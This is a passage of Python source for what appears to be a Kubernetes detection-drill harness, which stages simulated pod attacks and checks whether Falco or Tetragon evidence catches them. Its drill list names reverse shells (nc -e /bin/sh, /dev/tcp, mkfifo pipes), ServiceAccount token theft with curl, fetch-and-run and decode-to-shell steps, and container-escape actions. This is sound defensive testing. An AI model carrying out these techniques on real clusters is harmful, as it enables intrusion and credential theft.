        "give Tetragon's process_exec events for the pod's node, with the pod and container names",
        _stage_shadow,
        _because(SHADOW),
    ),
    Drill(
        "stdio-to-network",
        "stdout duplicated onto a network socket in the pod, under a Falco rule name of the operator's own, at Notice",
        "G570",
        "sensor-events",
        "give Falco's JSON output with evt.type, evt.rawres, fd.type and container.id",
        _stage_stdio,
        _because("network socket"),
    ),
    Drill(
        "metadata-connect",
        "a connection from the pod to the cloud metadata address, under a Falco rule name of the operator's own",
        "G570",
        "sensor-events",
        "give Falco's JSON output with evt.type, fd.sip and container.id",
        _stage_metadata,
        _because(METADATA_RULE),
    ),
    Drill(
        "dev-tcp",
        "a shell in the pod's own container whose command line redirects through /dev/tcp",
        "G570",
        "sensor-events",
        "give Tetragon's process_exec events for the pod, with the process arguments",
        _stage_dev_tcp,
        _because("/dev/tcp"),
    ),
    Drill(
        "nc-handed-shell",
        "nc run in the pod with -e /bin/sh, under a Falco rule name of the operator's own, at Notice",
        "G571",
        "sensor-events",
        "give Falco's JSON output with evt.type, proc.name, proc.cmdline and container.id",
        _stage_nc,
        _because("hands a shell"),
    ),
    Drill(
        "init-after-exit",
        "a process in an init container whose status says it had already terminated",
        "G572",
        "sensor-events",
        "give Tetragon's process_exec events, and the Pods with status.initContainerStatuses",
        _stage_init_late,
        _because("finishedAt"),
    ),
    Drill(
        "busybox-handed-shell",
        "busybox nc -e /bin/sh in the pod, under a Falco rule name of the operator's own, at Notice",
        "G573",
        "sensor-events",
        "give Falco's JSON output with evt.type, proc.name, proc.cmdline and container.id",
        _stage_busybox,
        _because("hands a shell"),
    ),
    Drill(
        "interpreter-shell",
        "python -c that calls a shell, under a Falco rule name of the operator's own, at Notice",
        "G574",
        "sensor-events",
        "give Falco's JSON output with evt.type, proc.name, proc.cmdline and container.id",
        _stage_python,
        _because("runs a shell"),
    ),
    Drill(
        "nsenter",
        "nsenter into another namespace from the pod, under a Falco rule name of the operator's own",
        "G575",
        "sensor-events",
        "give Falco's JSON output with evt.type, proc.name, proc.cmdline and container.id",
        _stage_nsenter,
        _because("another namespace"),
    ),
    Drill(
        "ssh-reverse",
        "ssh -R from the pod, under a Falco rule name of the operator's own, at Notice",
        "G576",
        "sensor-events",
        "give Falco's JSON output with evt.type, proc.name, proc.cmdline and container.id",
        _stage_ssh,
        _because("reverse tunnel"),
    ),
    Drill(
        "pipe-shell",
        "a shell in the pod whose command line pipes a shell to nc through mkfifo",
        "G577",
        "sensor-events",
        "give Falco's JSON output with evt.type, proc.name, proc.cmdline and container.id",
        _stage_pipe,
        _because("pipes a shell"),
    ),
    Drill(
        "kube-client",
        "kubectl exec run inside the pod, under a Falco rule name of the operator's own, at Notice",
        "G578",
        "sensor-events",
        "give Falco's JSON output with evt.type, proc.name, proc.cmdline and container.id",
        _stage_kubectl,
        _because("talks to the API"),
    ),
    Drill(
        "token-on-cmdline",
        "curl in the pod posting the ServiceAccount token file, under a Falco rule name of the operator's own",
        "G579",
        "sensor-events",
        "give Falco's JSON output with evt.type, proc.name, proc.cmdline and container.id, or Tetragon process_exec "
        "with the process arguments",
        _stage_token_line,
        _because("ServiceAccount token"),
    ),
    Drill(
        "decode-shell",
        "a shell in the pod that decodes base64 and pipes it to a shell",
        "G580",
        "sensor-events",
        "give Falco's JSON output with evt.type, proc.name, proc.cmdline and container.id, or Tetragon process_exec "
        "with the process arguments",
        _stage_decode,
        _because("decodes a payload"),
    ),
    Drill(
        "fetch-shell",
        "curl piped into a shell in the pod, under a Falco rule name of the operator's own",
        "G581",
        "sensor-events",
        "give Falco's JSON output with evt.type, proc.name, proc.cmdline and container.id, or Tetragon process_exec "
        "with the process arguments",
        _stage_fetch,
        _because("fetches a script"),
    ),
    Drill(
        "xxd-decode",
        "xxd -r piped into a shell in the pod",
        "G582",
        "sensor-events",
        "give Falco's JSON output with proc.cmdline, or Tetragon process_exec with the process arguments",
        _stage_xxd,
        _because("decodes a payload"),
    ),
    Drill(
        "mount-host",
        "mount -t proc from the pod, under a Falco rule name of the operator's own",
        "G583",
        "sensor-events",
        "give Falco's JSON output with proc.cmdline, or Tetragon process_exec with the process arguments",
        _stage_mount,
        _because("host filesystem"),
    ),
    Drill(
        "kernel-module",
        "modprobe from the pod, under a Falco rule name of the operator's own",
        "G584",
        "sensor-events",
        "give Falco's JSON output with proc.cmdline, or Tetragon process_exec with the process arguments",
        _stage_modprobe,
        _because("kernel module"),
    ),
    Drill(
        "host-disk",
        "dd of a host disk from the pod, under a Falco rule name of the operator's own",
        "G585",
        "sensor-events",
        "give Falco's JSON output with proc.cmdline, or Tetragon process_exec with the process arguments",
        _stage_dd,
        _because("host disk"),
    ),
    Drill(
        "host-write",
        "a shell in the pod appending to /etc/ld.so.preload",
        "G586",
        "sensor-events",
        "give Falco's JSON output with proc.cmdline, or Tetragon process_exec with the process arguments",
        _stage_preload,
        _because("host startup"),
    ),
    Drill(
        "unshare",
        "unshare -m from the pod, under a Falco rule name of the operator's own",
        "G588",
        "sensor-events",
        "give Falco's JSON output with proc.cmdline, or Tetragon process_exec with the process arguments",
        _stage_unshare,
        _because("new namespace"),
    ),
    Drill(
        "chroot",
        "chroot /host from the pod, under a Falco rule name of the operator's own",
        "G588",
        "sensor-events",
        "give Falco's JSON output with proc.cmdline, or Tetragon process_exec with the process arguments",
        _stage_chroot,
        _because("changes the root"),
    ),
    Drill(
        "filter-flush",
        "iptables -F from the pod, under a Falco rule name of the operator's own",
        "G589",
        "sensor-events",
        "give Falco's JSON output with proc.cmdline, or Tetragon process_exec with the process arguments",
        _stage_flush,
        _because("packet filter"),
    ),
    Drill(
        "setuid-chmod",
        "chmod 4755 of a shell from the pod, under a Falco rule name of the operator's own",
        "G590",
        "sensor-events",
        "give Falco's JSON output with proc.cmdline, or Tetragon process_exec with the process arguments",
        _stage_setuid,
        _because("setuid"),
    ),
    Drill(
        "pivot-root",
        "pivot_root /new from the pod, under a Falco rule name of the operator's own",
        "G593",
        "sensor-events",
        "give Falco's JSON output with proc.cmdline, or Tetragon process_exec with the process arguments",
        _stage_pivot,
        _because("pivot_root"),
    ),
    Drill(
        "priv-keep",
        "setpriv --reuid=0 from the pod, under a Falco rule name of the operator's own",
        "G594",
        "sensor-events",
        "give Falco's JSON output with proc.cmdline, or Tetragon process_exec with the process arguments",
        _stage_priv,
        _because("keeps privilege"),
    ),
    Drill(
        "sysctl-write",
        "sysctl -w kernel.modprobe from the pod, under a Falco rule name of the operator's own",
        "G595",
        "sensor-events",
        "give Falco's JSON output with proc.cmdline, or Tetragon process_exec with the process arguments",
        _stage_sysctl,
        _because("kernel control"),
    ),
    Drill(
        "proc1-root",
        "cat of a path under /proc/1/root from the pod, under a Falco rule name of the operator's own",
        "G596",
        "sensor-events",
        "give Falco's JSON output with proc.cmdline, or Tetragon process_exec with the process arguments",
        _stage_proc1,
        _because("/proc/1/root"),
    ),
    Drill(
        "kexec",
        "kexec -l from the pod, under a Falco rule name of the operator's own",
        "G597",
        "sensor-events",
        "give Falco's JSON output with proc.cmdline, or Tetragon process_exec with the process arguments",
        _stage_kexec,
        _because("kexec"),
    ),
    Drill(
        "bpf-load",
        "bpftool prog load from the pod, under a Falco rule name of the operator's own",
        "G598",
        "sensor-events",
        "give Falco's JSON output with proc.cmdline, or Tetragon process_exec with the process arguments",
        _stage_bpf,
        _because("bpftool"),
    ),
)


# -- running them -----------------------------------------------------------------------------------------------------


def _assess(inputs: Inputs, prof: Profile, digest: str) -> dict[str, Any]:
    log = runtime.read(inputs.audit, since=inputs.since) if inputs.audit is not None else None
    if log is not None and inputs.policy is not None:
        policy = auditpolicy.load(inputs.policy)
        auditpolicy.apply(policy, log)
    sensed = sensors.read(inputs.sensor) if inputs.sensor is not None else None
    return assess.assess_documents(
        copy.deepcopy(inputs.docs),
        prof,
        input_digest=digest,
        log=log,
        sensors=sensed,
        canary=inputs.canary,
        collected_at=inputs.since,
    )


def _unwritten(drill: Drill, policy: str | None) -> str:
    """Why the audit policy would never write this drill's attack; "" when it would, or no policy was given."""
    if policy is None or drill.written_as is None:
        return ""
    why = auditpolicy.unwritten(auditpolicy.load(policy), *drill.written_as)
    return f"the audit policy does not write it ({why}), so the log would never hold this attack" if why else ""


def _when(inputs: Inputs) -> datetime | None:
    """When the drills' events happen: in the middle of what the audit log covers, after the collection time; else
    a minute after the collection time. None when nothing places them in time."""
    since = runtime.parse_time(inputs.since) if inputs.since else None
    if inputs.audit is not None:
        log = runtime.read(inputs.audit, since=inputs.since)
        if log.first is not None and log.last is not None:
            start = max(log.first, since) if since is not None else log.first
            if start <= log.last:
                return start + (log.last - start) / 2
    return since + timedelta(minutes=1) if since is not None else None


def _targets(report: dict[str, Any], docs: list[dict[str, Any]]) -> list[Target]:
    pods = {f"Pod/{_ns(d)}/{_name(d)}": d for d in docs if isinstance(d, dict) and d.get("kind") == "Pod"}
    return [
        Target(str(w["workload"]), pods[str(w["workload"])])
        for w in sorted(report.get("workloads", []), key=lambda w: str(w.get("workload")))
        if w.get("verdict") == "contained" and str(w.get("workload")) in pods
    ]


def run(
    docs: list[dict[str, Any]],
    prof: Profile,
    *,
    digest: str,
    audit: list[str] | None = None,
    sensor: list[str] | None = None,
    since: str | None = None,
    only: tuple[str, ...] = (),
    policy: str | None = None,
    canary: str | None = None,
) -> Report:
    """Every drill (or those named in ``only``) against the first pod the baseline reads contained, with the same
    audit policy and canary the review was given."""
    base_inputs = Inputs(docs, audit, sensor, since, policy, canary)
    baseline = _assess(base_inputs, prof, digest)
    report = Report(baseline=str(baseline.get("verdict", "")))
    chosen = [d for d in DRILLS if not only or d.id in only]
    targets = _targets(baseline, docs)
    if not targets:
        report.why_none = (
            "no exported Pod reads contained in the baseline: a drill needs a pod the review reads contained, as a "
            "cluster export's Pods with their status"
        )
        report.results = [Result(d, NOT_STAGED, report.why_none) for d in chosen]
        return report
    target = targets[0]
    report.target = target.ref
    when = _when(base_inputs)
    for drill in chosen:
        if when is None:
            why = "nothing places the attack in time: give --collected-at, or an audit log with dated events"
            report.results.append(Result(drill, NOT_STAGED, why))
            continue
        unwritten = _unwritten(drill, policy) if audit is not None else ""
        if unwritten:
            report.results.append(Result(drill, NOT_STAGED, unwritten))
            continue
        inputs = Inputs(copy.deepcopy(docs), list(audit) if audit is not None else None, None, since, policy, canary)
        inputs.sensor = list(sensor) if sensor is not None else None
        pod = next(d for d in inputs.docs if isinstance(d, dict) and d.get("kind") == "Pod" and _same(d, target.pod))
        staged_on = Target(target.ref, pod)
        why = drill.stage(inputs, staged_on, when.astimezone(UTC).strftime("%Y-%m-%dT%H:%M:%SZ"))
        if why:
            report.results.append(Result(drill, NOT_STAGED, why))
            continue
        after = _assess(inputs, prof, digest)
        caught, detail = drill.judge(baseline, after, staged_on)
        verdict = str(_workload(after, target.ref).get("verdict", ""))
        report.results.append(Result(drill, CAUGHT if caught else MISSED, detail, verdict))
    return report


def _same(a: dict[str, Any], b: dict[str, Any]) -> bool:
    return (_ns(a), _name(a)) == (_ns(b), _name(b))


def render_text(report: dict[str, Any]) -> list[str]:
    s = report["summary"]
    lines = [
        f"drill: {s['caught']} caught, {s['missed']} missed, {s['notStaged']} not staged (exit {report['exitCode']})",
    ]
    if report.get("target"):
        lines.append(f"target: {report['target']} (baseline {report['baseline']})")
    if report.get("whyNone"):
        lines.append(f"no drill staged: {report['whyNone']}")
    for d in report["drills"]:
        lines.append(f"  {d['result'].upper():<10} {d['id']}: {d['attack']}")
        lines.append(f"             {d['detail']}")
        if d.get("advice"):
            lines.append(f"             to catch it: {d['advice']}")
    lines.append(report["note"])
    return lines
